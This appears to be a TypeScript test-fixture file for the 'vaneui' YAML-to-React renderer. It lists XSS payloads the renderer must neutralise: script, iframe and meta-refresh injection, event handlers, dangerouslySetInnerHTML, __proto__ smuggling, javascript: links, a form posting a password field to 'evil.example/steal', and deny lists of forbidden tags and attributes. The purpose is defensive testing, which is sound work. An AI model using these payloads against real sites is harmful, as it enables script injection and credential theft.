// `vaneui` fences that must never inject markup or run script, with or without a policy.

/** A `vaneui` fence around a YAML body. */
export const fence = (yaml: string): string => ['```vaneui', yaml, '```'].join('\n');

export interface FencePayload {
  name: string;
  yaml: string;
  /** A prop that stays (it is inert) makes React log a development warning. */
  warns?: boolean;
}

/** Element names the `tag` prop and `as`, its new name, must never produce, in the casings a fence can spell them. */
export const FORBIDDEN_TAGS: readonly string[] = [
  'script', 'SCRIPT', 'Script',
  'style', 'iframe', 'IFRAME', 'frame', 'frameset', 'object', 'embed', 'applet',
  'link', 'meta', 'base', 'template', 'noscript', 'svg', 'math',
  'form', 'input', 'button', 'textarea', 'select', 'option', 'fieldset',
];

/** Object.prototype keys: a lookup into a plain object would find a value for each. */
export const INHERITED_KEYS: readonly string[] = ['constructor', 'toString', '__proto__', 'valueOf', 'hasOwnProperty'];

/** The payloads as a fence writes them with the `tag` prop, and those that name no element. */
const BASE_PAYLOADS: readonly FencePayload[] = [
  { name: 'script element through tag', yaml: 'Text:\n  tag: script\n  children: "alert(document.domain)"' },
  { name: 'iframe with srcDoc', yaml: 'Card:\n  tag: iframe\n  srcDoc: "<script>alert(1)</script>"' },
  { name: 'srcdoc in lower case', yaml: 'Card:\n  srcdoc: "<script>alert(1)</script>"' },
  { name: 'srcDoc in upper case', yaml: 'Card:\n  SRCDOC: "<script>alert(1)</script>"' },
  { name: 'style element through tag', yaml: 'Text:\n  tag: style\n  children: "body { display: none }"' },
  { name: 'meta refresh', yaml: 'Text:\n  tag: meta\n  httpEquiv: refresh\n  content: "0;url=https://evil.example"' },
  { name: 'meta refresh, attribute spelling', yaml: 'Text:\n  tag: meta\n  http-equiv: refresh\n  content: "0;url=https://evil.example"' },
  { name: 'httpEquiv on a default element', yaml: 'Text:\n  httpEquiv: refresh\n  HTTP-EQUIV: refresh\n  children: x' },
  { name: 'base element through tag', yaml: 'Text:\n  tag: base\n  href: https://evil.example/' },
  // The `action` stays as an inert attribute of the <div>, which React warns about.
  { name: 'form with an action', yaml: 'Card:\n  tag: form\n  action: https://evil.example/steal', warns: true },
  { name: 'event handlers in any casing', yaml: 'Card:\n  onClick: "alert(1)"\n  onclick: "alert(2)"\n  ONLOAD: "alert(3)"\n  OnError: "alert(4)"\n  children: x' },
  { name: 'dangerouslySetInnerHTML', yaml: 'Card:\n  dangerouslySetInnerHTML:\n    __html: "<img src=x onerror=alert(1)>"' },
  { name: 'props smuggled under __proto__', yaml: 'Card:\n  __proto__:\n    dangerouslySetInnerHTML:\n      __html: "<img src=x onerror=alert(1)>"\n    tag: script\n  children: x' },
  ...FORBIDDEN_TAGS.map((tag) => ({ name: `tag: ${tag}`, yaml: `Text:\n  tag: ${tag}\n  children: x` })),
];

/** A line of a fence's YAML that sets the `tag` prop. */
const TAG_LINE = /^(\s*)tag: /gm;

/** The payloads that use `tag`, with `as`, its new name, in its place. */
export const AS_PAYLOADS: readonly FencePayload[] = [
  ...BASE_PAYLOADS.filter(({ yaml }) => yaml.match(TAG_LINE)).map((payload) => {
    const name = payload.name.replace(/\btag\b/, 'as');
    return { ...payload, name: name === payload.name ? `${name}, with as for tag` : name, yaml: payload.yaml.replace(TAG_LINE, '$1as: ') };
  }),
  { name: 'as in the verbose form', yaml: 'component: Text\nas: script\nchildren: "alert(1)"' },
  { name: 'as on a Text in a Card, next to a sibling', yaml: 'Card:\n  - Text:\n      as: script\n      text: "alert(1)"\n  - Text: next' },
  // `Text as: script` is the component `Text` with the flag `as` (true) and the text "script".
  { name: 'as as a flag of the shorthand form', yaml: 'Text as: script' },
  { name: 'as as a flag, with a map', yaml: 'Text as:\n  children: x' },
  { name: 'as after a safe tag', yaml: 'Text:\n  tag: section\n  as: script\n  children: "alert(1)"' },
  { name: 'as before a safe tag', yaml: 'Text:\n  as: script\n  tag: section\n  children: "alert(1)"' },
  { name: 'two forbidden elements, tag and as', yaml: 'Text:\n  tag: script\n  as: iframe\n  children: x' },
  { name: 'a safe as after a forbidden tag', yaml: 'Text:\n  tag: script\n  as: section\n  children: "alert(1)"' },
  { name: 'as as a list', yaml: 'Text:\n  as: [script]\n  children: "alert(1)"' },
  { name: 'as with a space before the name', yaml: 'Text:\n  as: " script"\n  children: "alert(1)"' },
  { name: 'as with a tab and a newline in the name', yaml: 'Text:\n  as: "scr\\tipt\\n"\n  children: "alert(1)"' },
];

/** No component reads these spellings, so they stay inert attributes. */
const SPELLED_PAYLOADS: readonly FencePayload[] = ['TAG', 'Tag', 'AS', 'As'].map((name) => ({
  name: `${name}: script`,
  yaml: `Text:\n  ${name}: script\n  children: "alert(1)"`,
  warns: true,
}));

/** Payloads that are not the one root of a fence, or sit in children written as a map. */
const PLACED_PAYLOADS: readonly FencePayload[] = [
  { name: 'a script element in a list of roots', yaml: '- Text: first\n- Text:\n    tag: script\n    children: "alert(1)"' },
  { name: 'a script element in the second of two roots', yaml: 'Title: first\nText:\n  tag: script\n  children: "alert(1)"' },
  { name: 'srcDoc and event handlers in a list of roots', yaml: '- Card:\n    srcDoc: "<script>alert(1)</script>"\n    onClick: "alert(1)"\n    ONLOAD: "alert(2)"\n    children: x' },
  { name: 'a script element in children written as a map', yaml: 'Card:\n  Title: first\n  Text:\n    tag: script\n    children: "alert(1)"' },
  { name: 'an iframe in children written as a map, under children:', yaml: 'Card:\n  children:\n    Card:\n      tag: iframe\n      srcDoc: "<script>alert(1)</script>"' },
  { name: 'dangerouslySetInnerHTML next to children written as a map', yaml: 'Card:\n  dangerouslySetInnerHTML:\n    __html: "<img src=x onerror=alert(1)>"\n  Text: x' },
  { name: 'a javascript: link in children written as a map', yaml: 'Card:\n  Link:\n    href: "javascript:alert(1)"\n    text: x' },
  { name: 'markup as a key of a map', yaml: 'Card:\n  "<img src=x onerror=alert(1)>": x\n  "Text src=x onError": x', warns: true },
  { name: '__proto__ as the second root', yaml: 'Text: first\n__proto__:\n  tag: script\n  children: x' },
];

export const PAYLOADS: readonly FencePayload[] = [...BASE_PAYLOADS, ...AS_PAYLOADS, ...SPELLED_PAYLOADS, ...PLACED_PAYLOADS];

/** Elements no payload may produce (lower case; compare against lower-cased markup). */
export const FORBIDDEN_ELEMENTS: readonly string[] = [...new Set(FORBIDDEN_TAGS.map((tag) => tag.toLowerCase())), 'img'];

/** Attributes no payload may produce (lower case). */
export const FORBIDDEN_ATTRIBUTES = /^(?:srcdoc|http-equiv|httpequiv|on.+)$/;

/** `rel="opener"` lets the opened page navigate the reader's tab. */
export const OPENER_PAYLOADS: readonly FencePayload[] = [
  { name: 'Link with rel: opener', yaml: 'Link:\n  href: https://example.com/\n  target: _blank\n  rel: opener\n  text: read' },
  { name: 'Button with rel: opener', yaml: 'Button:\n  href: https://example.com/\n  target: _blank\n  rel: opener\n  text: read' },
  { name: 'opener among other keywords, upper case', yaml: 'Link:\n  href: https://example.com/\n  target: _blank\n  rel: "nofollow OPENER external"\n  text: read' },
  { name: 'opener after a tab and a newline', yaml: 'Link:\n  href: https://example.com/\n  target: _blank\n  rel: "nofollow\\topener\\nexternal"\n  text: read' },
  { name: 'rel in another spelling', yaml: 'Link:\n  href: https://example.com/\n  target: _blank\n  REL: opener\n  text: read', warns: true },
  { name: 'rel as a list', yaml: 'Button:\n  href: https://example.com/\n  target: _blank\n  rel: [opener]\n  text: read', warns: true },
  { name: 'Card link with rel: opener', yaml: 'Card:\n  href: https://example.com/\n  target: _blank\n  rel: opener\n  children: read' },
];

/** The `rel` keywords of an attribute value, as the browser splits them (ASCII whitespace, any case). */
export const relKeywords = (value: string): string[] =>
  value.split(/[\t\n\f\r ]+/).filter((token) => token !== '').map((token) => token.toLowerCase());

/** Elements of a rendered tree whose `rel` keeps the opener. */
export const elementsWithOpener = (root: Element): Element[] =>
  [...root.querySelectorAll('[rel], [REL]')].filter((el) => relKeywords(el.getAttribute('rel') ?? '').includes('opener'));

/** The same check on server markup: every `rel="..."` value in it. */
export const markupWithOpener = (html: string): string[] =>
  [...html.matchAll(/\srel="([^"]*)"/gi)].map((match) => match[1]).filter((value) => relKeywords(value).includes('opener'));

/** React throws when it writes these as text. */
export const TEXTLESS_VALUES: ReadonlyArray<[kind: string, yaml: string]> = [
  ['a map whose own toString is a number', '{toString: 1}'],
  ['a map whose own toString is null', '{toString: null}'],
  ['a list holding such a map', '[{toString: 1}]'],
];

/** A fence whose component has a prop holding a value, and the same fence without that prop. */
export interface TextlessPropPayload {
  name: string;
  /** The fence's YAML with the prop holding the value written `value`. */
  yaml: (value: string) => string;
  /** The same YAML without the prop: what the fence renders once the prop is dropped. */
  without: string;
}

export const TEXTLESS_PROP_PAYLOADS: readonly TextlessPropPayload[] = [
  { name: 'title on a Text', yaml: (v) => `Text:\n  title: ${v}\n  text: hi`, without: 'Text:\n  text: hi' },
  { name: 'aria-label on a Text', yaml: (v) => `Text:\n  aria-label: ${v}\n  text: hi`, without: 'Text:\n  text: hi' },
  { name: 'a data attribute on a Text', yaml: (v) => `Text:\n  data-x: ${v}\n  text: hi`, without: 'Text:\n  text: hi' },
  { name: 'alt on an Img', yaml: (v) => `Img:\n  src: /i.png\n  alt: ${v}`, without: 'Img:\n  src: /i.png' },
  { name: 'width on an Img', yaml: (v) => `Img:\n  src: /i.png\n  alt: A picture\n  width: ${v}`, without: 'Img:\n  src: /i.png\n  alt: A picture' },
  { name: 'title on a Link', yaml: (v) => `Link:\n  href: /docs\n  title: ${v}\n  text: Docs`, without: 'Link:\n  href: /docs\n  text: Docs' },
  { name: 'lang on a Link', yaml: (v) => `Link:\n  href: /docs\n  lang: ${v}\n  text: Docs`, without: 'Link:\n  href: /docs\n  text: Docs' },
  { name: 'target on a Button link', yaml: (v) => `Button:\n  href: /docs\n  target: ${v}\n  text: Docs`, without: 'Button:\n  href: /docs\n  text: Docs' },
  { name: 'title on a Badge', yaml: (v) => `Badge success:\n  title: ${v}\n  text: Live`, without: 'Badge success:\n  text: Live' },
  {
    name: 'title on a Text in a Card, next to a sibling',
    yaml: (v) => `Card:\n  - Text:\n      title: ${v}\n      text: hi\n  - Text: next`,
    without: 'Card:\n  - Text:\n      text: hi\n  - Text: next',
  },
  { name: 'title in the verbose form', yaml: (v) => `component: Text\ntitle: ${v}\ntext: hi`, without: 'component: Text\ntext: hi' },
  // The id is the React key too.
  { name: 'id on a Text', yaml: (v) => `Text:\n  id: ${v}\n  text: hi`, without: 'Text:\n  text: hi' },
  {
    name: 'id on a Text in a Col, next to a sibling',
    yaml: (v) => `Col:\n  - Text:\n      id: ${v}\n      text: one\n  - Text: two`,
    without: 'Col:\n  - Text:\n      text: one\n  - Text: two',
  },
];

/** React throws on these as a child. */
export const NODELESS_VALUES: ReadonlyArray<[kind: string, yaml: string]> = [
  ['a plain map', '{a: 1}'],
  ['an empty map', '{}'],
  ['a list holding a map', '[{a: 1}]'],
  ['a list holding a list holding a map', '[[{a: 1}]]'],
  ['a map whose own toString is a number', '{toString: 1}'],
];

/** The only props in the default registry that a component renders as content. */
export const CHILD_PROP_PAYLOADS: readonly TextlessPropPayload[] = [
  {
    name: 'icon on a ListItem',
    yaml: (v) => `List:\n  - ListItem:\n      icon: ${v}\n      text: item`,
    without: 'List:\n  - ListItem:\n      text: item',
  },
  {
    name: 'icon on a ListItem, next to a sibling with a text icon',
    yaml: (v) => `List:\n  - ListItem:\n      icon: ${v}\n      text: first\n  - ListItem:\n      icon: "+"\n      text: second`,
    without: 'List:\n  - ListItem:\n      text: first\n  - ListItem:\n      icon: "+"\n      text: second',
  },
  {
    name: 'icon on a ListItem in the verbose form',
    yaml: (v) => `component: List\nchildren:\n  - component: ListItem\n    icon: ${v}\n    text: item`,
    without: 'component: List\nchildren:\n  - component: ListItem\n    text: item',
  },
  {
    name: 'icon on a ListItem in a Card',
    yaml: (v) => `Card:\n  - Title: Steps\n  - List:\n      - ListItem:\n          icon: ${v}\n          text: item`,
    without: 'Card:\n  - Title: Steps\n  - List:\n      - ListItem:\n          text: item',
  },
  { name: 'cite on a Blockquote', yaml: (v) => `Blockquote:\n  cite: ${v}\n  text: quote`, without: 'Blockquote:\n  text: quote' },
  {
    name: 'cite on a Blockquote in a Col, next to a sibling',
    yaml: (v) => `Col:\n  - Blockquote:\n      cite: ${v}\n      text: quote\n  - Text: next`,
    without: 'Col:\n  - Blockquote:\n      text: quote\n  - Text: next',
  },
];

/** No YAML value is a component theme, so each must be dropped. */
export const THEME_VALUES: ReadonlyArray<[kind: string, yaml: string]> = [
  ['a string', 'dark'],
  ['a number', '1'],
  ['true', 'true'],
  ['null', 'null'],
  ['a map', '{a: 1}'],
  ['a list', '[a, b]'],
];

/** A chart writes a label cell with `String(cell)`, so these count as a missing cell. */
export const NOT_TEXT_CELL_VALUES: ReadonlyArray<[kind: string, yaml: string]> = [
  ['a map whose own toString is a number', '{toString: 1}'],
  ['a map whose own toString is null', '{toString: null}'],
  ['a list holding such a map', '[{toString: 1}]'],
  ['a plain map', '{a: 1}'],
  ['an empty map', '{}'],
  ['a list', '[1, 2]'],
  ['a list holding a plain map', '[{a: 1}]'],
];

/** A chart fence whose first row's label cell holds a value, and the same fence without that cell. */
export interface ChartCellPayload {
  name: string;
  /** The fence's YAML with the first row's label cell holding the value written `value`. */
  yaml: (value: string) => string;
  /** The same YAML with that cell left out: what the fence renders once the cell counts as missing. */
  without: string;
  /** The labels of the other rows, which still show. */
  labels: readonly string[];
  /** The name of the label column, as the fence's YAML writes it (the chart prop and each row's key). */
  column: string;
}

const rows = (indent: string, lines: readonly string[]): string => lines.map((line) => `${indent}  - ${line}`).join('\n');

/** An x/y chart whose `x` column holds month names. */
const cartesianCell = (chart: string, extra = ''): ChartCellPayload => ({
  name: `the x column of a ${chart}`,
  yaml: (v) => `${chart}:\n  x: month\n${extra}  data:\n${rows('  ', [`{month: ${v}, web: 3, mobile: 1}`, '{month: Feb, web: 5, mobile: 2}', '{month: Mar, web: 4, mobile: 6}'])}`,
  without: `${chart}:\n  x: month\n${extra}  data:\n${rows('  ', ['{web: 3, mobile: 1}', '{month: Feb, web: 5, mobile: 2}', '{month: Mar, web: 4, mobile: 6}'])}`,
  labels: ['Feb', 'Mar'],
  column: 'month',
});

export const CHART_CELL_PAYLOADS: readonly ChartCellPayload[] = [
  cartesianCell('BarChart'),
  cartesianCell('LineChart'),
  cartesianCell('AreaChart'),
  cartesianCell('ComboChart', '  bars: [web]\n  lines: [mobile]\n'),
  {
    name: 'the x column of a LineChart on a time axis',
    yaml: (v) => `LineChart:\n  x: day\n  timeAxis: true\n  data:\n${rows('  ', [`{day: ${v}, visits: 3}`, '{day: "2026-03-03", visits: 5}', '{day: "2026-03-04", visits: 4}'])}`,
    without: `LineChart:\n  x: day\n  timeAxis: true\n  data:\n${rows('  ', ['{visits: 3}', '{day: "2026-03-03", visits: 5}', '{day: "2026-03-04", visits: 4}'])}`,
    labels: ['2026-03-03', '2026-03-04'],
    column: 'day',
  },
  {
    name: 'the label column of a ScatterChart',
    yaml: (v) => `ScatterChart:\n  x: income\n  y: rent\n  label: city\n  data:\n${rows('  ', [`{city: ${v}, income: 21, rent: 1100}`, '{city: Porto, income: 18, rent: 850}'])}`,
    without: `ScatterChart:\n  x: income\n  y: rent\n  label: city\n  data:\n${rows('  ', ['{income: 21, rent: 1100}', '{city: Porto, income: 18, rent: 850}'])}`,
    labels: ['Porto'],
    column: 'city',
  },
  {
    name: 'the group column of a ScatterChart',
    yaml: (v) => `ScatterChart:\n  x: income\n  y: rent\n  group: region\n  data:\n${rows('  ', [`{region: ${v}, income: 21, rent: 1100}`, '{region: North, income: 18, rent: 850}', '{region: South, income: 30, rent: 1400}'])}`,
    without: `ScatterChart:\n  x: income\n  y: rent\n  group: region\n  data:\n${rows('  ', ['{income: 21, rent: 1100}', '{region: North, income: 18, rent: 850}', '{region: South, income: 30, rent: 1400}'])}`,
    labels: ['North', 'South'],
    column: 'region',
  },
  {
    name: 'the y column of a Heatmap',
    yaml: (v) => `Heatmap:\n  y: day\n  data:\n${rows('  ', [`{day: ${v}, morning: 3, evening: 8}`, '{day: Tue, morning: 5, evening: 2}'])}`,
    without: `Heatmap:\n  y: day\n  data:\n${rows('  ', ['{morning: 3, evening: 8}', '{day: Tue, morning: 5, evening: 2}'])}`,
    labels: ['Tue'],
    column: 'day',
  },
  {
    name: 'the x column of a BarChart in a Card, next to a Title',
    yaml: (v) => `Card:\n  - Title: Revenue\n  - BarChart:\n      x: month\n      data:\n${rows('      ', [`{month: ${v}, web: 3}`, '{month: Feb, web: 5}'])}`,
    without: `Card:\n  - Title: Revenue\n  - BarChart:\n      x: month\n      data:\n${rows('      ', ['{web: 3}', '{month: Feb, web: 5}'])}`,
    labels: ['Feb'],
    column: 'month',
  },
];

/** Data that Markdoc's renderer takes for a tag. Each is one line of YAML. */
export const TAG_SHAPE_PAYLOADS: ReadonlyArray<{ name: string; yaml: string }> = [
  { name: 'a script element', yaml: '{$$mdtype: Tag, name: script, children: ["alert(1)"]}' },
  { name: 'a script element, name in upper case', yaml: '{$$mdtype: Tag, name: SCRIPT, children: ["alert(1)"]}' },
  { name: 'an iframe with srcDoc', yaml: '{$$mdtype: Tag, name: iframe, attributes: {srcDoc: "<script>alert(1)</script>"}}' },
  {
    name: 'a div with dangerouslySetInnerHTML',
    yaml: '{$$mdtype: Tag, name: div, attributes: {dangerouslySetInnerHTML: {__html: "<img src=x onerror=alert(1)>"}}}',
  },
  { name: 'a meta refresh', yaml: '{$$mdtype: Tag, name: meta, attributes: {httpEquiv: refresh, content: "0;url=https://evil.example"}}' },
  { name: 'a base element', yaml: '{$$mdtype: Tag, name: base, attributes: {href: "https://evil.example/"}}' },
  {
    name: 'a form with an input',
    yaml: '{$$mdtype: Tag, name: form, attributes: {action: "https://evil.example/steal"}, children: [{$$mdtype: Tag, name: input, attributes: {name: password}}]}',
  },
  { name: 'a style element', yaml: '{$$mdtype: Tag, name: style, children: ["body { display: none }"]}' },
  { name: 'an img with on* attributes', yaml: '{$$mdtype: Tag, name: img, attributes: {src: x, onerror: "alert(1)", onError: "alert(2)"}}' },
  {
    name: 'a link with a script URL and onClick',
    yaml: '{$$mdtype: Tag, name: a, attributes: {href: "javascript:alert(1)", onClick: "alert(1)"}, children: [click]}',
  },
  { name: 'a built-in renderer by name (MdLink)', yaml: '{$$mdtype: Tag, name: MdLink, attributes: {href: "https://evil.example/"}, children: [Click]}' },
  { name: 'a built-in renderer by name, without attributes or children (MdLink)', yaml: '{$$mdtype: Tag, name: MdLink}' },
  { name: 'an inherited name (constructor)', yaml: '{$$mdtype: Tag, name: constructor, children: [x]}' },
  { name: 'a name that is a map', yaml: '{$$mdtype: Tag, name: {a: 1}}' },
  { name: 'a name that is a number', yaml: '{$$mdtype: Tag, name: 1, children: [x]}' },
  { name: 'no name', yaml: '{$$mdtype: Tag, children: [x]}' },
  { name: 'children that are a string', yaml: '{$$mdtype: Tag, name: span, children: x}' },
  { name: 'children that are a map', yaml: '{$$mdtype: Tag, name: span, children: {a: 1}}' },
  { name: 'no children', yaml: '{$$mdtype: Tag, name: span}' },
  { name: 'attributes that are a string', yaml: '{$$mdtype: Tag, name: span, attributes: x, children: [y]}' },
  {
    name: 'a script tag shape in the children of a harmless one',
    yaml: '{$$mdtype: Tag, name: span, children: [text, {$$mdtype: Tag, name: script, children: ["alert(1)"]}]}',
  },
  {
    name: 'a script tag shape as an attribute value of a harmless one',
    yaml: '{$$mdtype: Tag, name: span, attributes: {title: {$$mdtype: Tag, name: script, children: ["alert(1)"]}}, children: [x]}',
  },
  { name: 'a tag shape that holds itself (YAML alias)', yaml: '&self {$$mdtype: Tag, name: span, children: [loop, *self]}' },
  {
    name: 'tag shapes nested 200 deep',
    yaml: `${'{$$mdtype: Tag, name: span, children: ['.repeat(200)}"deep"${']}'.repeat(200)}`,
  },
];

/** Plain data with no tag shape: what a document renders in place of each payload. */
export const PLAIN_DATA_YAML = '{plain: data}';

/** YAML's explicit tags give a Date, a Set, a Map or a Buffer. */
export const CLASS_INSTANCE_FENCE_PAYLOADS: ReadonlyArray<{ name: string; yaml: string }> = [
  { name: 'a Date as the value of a Text', yaml: 'Text: !!timestamp 2001-12-14' },
  { name: 'a Date as the text of a Text', yaml: 'Text:\n  text: !!timestamp 2001-12-14' },
  { name: 'a Date as a title', yaml: 'Text:\n  title: !!timestamp 2001-12-14\n  text: hi' },
  { name: 'a Date as an aria-label', yaml: 'Text:\n  aria-label: !!timestamp 2001-12-14\n  text: hi' },
  { name: 'a Date as a data attribute', yaml: 'Text:\n  data-published: !!timestamp 2001-12-14\n  text: hi' },
  { name: 'a Date as the href of a Link', yaml: 'Link:\n  href: !!timestamp 2001-12-14\n  text: Docs' },
  { name: 'a Date as an id', yaml: 'Text:\n  id: !!timestamp 2001-12-14\n  text: hi' },
  { name: 'a Set holding a map as children', yaml: 'Text:\n  children: !!set {? {b: 1}}' },
  { name: 'a Set of text as the value of a Badge', yaml: 'Badge: !!set {? a}' },
  { name: 'a Map holding a map in a Card', yaml: 'Card:\n  - Text: !!omap [{k: {c: 1}}]' },
  { name: 'a Map as a title', yaml: 'Text:\n  title: !!omap [{k: v}]\n  text: hi' },
  { name: 'a Buffer as the value of a Text', yaml: 'Text: !!binary aGVsbG8=' },
  { name: 'a Buffer as a title', yaml: 'Text:\n  title: !!binary aGVsbG8=\n  text: hi' },
  { name: 'a Set holding a tag shape as children', yaml: 'Text:\n  children: !!set {? {$$mdtype: Tag, name: script, children: [x]}}' },
  { name: 'a Date in a list of children', yaml: 'Card:\n  - !!timestamp 2001-12-14\n  - Text: after' },
];

export const NOT_AN_ELEMENT_VALUES: ReadonlyArray<[kind: string, yaml: string]> = [
  ['script', 'script'],
  ['script in upper case', 'SCRIPT'],
  ['an element that is no text element (form)', 'form'],
  ['a custom element', 'my-widget'],
  ['the name of a component', 'Card'],
  ['a name with a space before it', '" section"'],
  ['a name with a line break after it', '"section\\n"'],
  ['two names', 'section script'],
  ['an empty string', '""'],
  ['null', 'null'],
  ['a number', '1'],
  ['zero', '0'],
  ['NaN', '.nan'],
  ['Infinity', '.inf'],
  ['true', 'true'],
  ['false', 'false'],
  ['a map', '{a: 1}'],
  ['an empty map', '{}'],
  ['a map that reads as a component', '{Text: script}'],
  ['a list holding a forbidden element', '[script]'],
  ['a list holding a safe element', '[section]'],
  ['an empty list', '[]'],
  ['a map shaped like a Markdoc tag', '{$$mdtype: Tag, name: script, attributes: {}, children: ["alert(1)"]}'],
  ['a map shaped like a React element', '{$$typeof: react.element, type: script, props: {children: x}}'],
  ...INHERITED_KEYS.map((key): [string, string] => [`the inherited name ${key}`, key]),
  // Dropped before `as` was checked too: values that cannot be text, and class instances.
  ['a map whose own toString is a number', '{toString: 1}'],
  ['a map whose own toString is an element name', '{toString: script}'],
  ['a Date', '!!timestamp 2001-12-14'],
  ['a Set holding an element name', '!!set {? script}'],
  ['a Map', '!!omap [{script: 1}]'],
  ['a Buffer of an element name', '!!binary c2NyaXB0'],
];

/** Fences whose component has an `as` holding a value of `NOT_AN_ELEMENT_VALUES`, and the same fence without it. */
export const AS_PROP_PAYLOADS: readonly TextlessPropPayload[] = [
  { name: 'as on a Text', yaml: (v) => `Text:\n  as: ${v}\n  text: hi`, without: 'Text:\n  text: hi' },
  {
    name: 'as on a Text in a Card, next to a sibling, in the verbose form',
    yaml: (v) => `component: Card\nchildren:\n  - component: Text\n    as: ${v}\n    text: hi\n  - component: Text\n    text: next`,
    without: 'component: Card\nchildren:\n  - component: Text\n    text: hi\n  - component: Text\n    text: next',
  },
  // Each name is checked on its own: a dropped `as` leaves the element its `tag` names.
  {
    name: 'as on a Card, next to a safe tag',
    yaml: (v) => `Card:\n  tag: section\n  as: ${v}\n  children: Body`,
    without: 'Card:\n  tag: section\n  children: Body',
  },
];
